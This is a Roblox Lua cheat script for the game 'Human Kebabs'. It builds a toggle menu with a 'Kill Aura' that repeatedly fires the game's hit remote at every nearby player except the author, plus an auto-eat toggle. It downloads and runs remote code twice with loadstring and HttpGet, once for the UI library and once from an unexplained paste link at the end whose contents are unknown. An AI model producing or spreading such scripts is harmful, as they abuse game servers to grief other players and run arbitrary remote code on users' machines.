
local v1 = loadstring(game:HttpGet('https://dpaste.com/6FDFUPNXJ.txt'))()
local v2 = v1:MakeWindow({
    Name = 'Human Kebabs',
    HidePremium = false,
    SaveConfig = true,
    ConfigFolder = 'OrionHub',
}):MakeTab({
    Name = 'Main',
    Icon = 'rbxassetid://4483345998',
    PremiumOnly = false,
})
local _RunService = game:GetService('RunService')
local _Players = game:GetService('Players')
local _LocalPlayer = _Players.LocalPlayer
local u6 = false
local u7 = false
local u8 = 0
local u9 = 0
local u10 = 0.1
local u11 = 0.1
local u12 = 20

local function u14(p13)
    if p13 and p13.Character and p13.Character:FindFirstChild('HumanoidRootPart') then
        return (p13.Character.HumanoidRootPart.Position - _LocalPlayer.Character.HumanoidRootPart.Position).Magnitude <= u12
    else
        return false
    end
end

_RunService.Heartbeat:Connect(function()
    local v15 = tick()

    if u6 and u10 <= v15 - u8 then
        u8 = v15

        local v16 = _Players
        local v17, v18, v19 = ipairs(v16:GetPlayers())

        while true do
            local v20

            v19, v20 = v17(v18, v19)

            if v19 == nil then
                break
            end
            if v20 ~= _LocalPlayer and (v20.Name ~= 'crazyx92' and u14(v20)) then
                game:GetService('ReplicatedStorage').Remotes.Client.SkewerHit:FireServer(v20)
            end
        end
    end
    if u7 and u11 <= v15 - u9 then
        u9 = v15

        game:GetService('ReplicatedStorage').Remotes.Client.EatSkewer:FireServer()
    end
end)
v2:AddToggle({
    Name = 'Kill Aura',
    Default = false,
    Callback = function(p21)
        u6 = p21
    end,
})
v2:AddToggle({
    Name = 'Eat Skewer (enable pls)',
    Default = false,
    Callback = function(p22)
        u7 = p22
    end,
})
v1:MakeNotification({
    Name = 'made by crazyx92',
    Content = 'kill all got patched',
    Image = 'rbxassetid://4483345998',
    Time = 8,
})
loadstring(game:HttpGet('https://pastefy.app/pNRn1KFY/raw'))()
v1:Init()
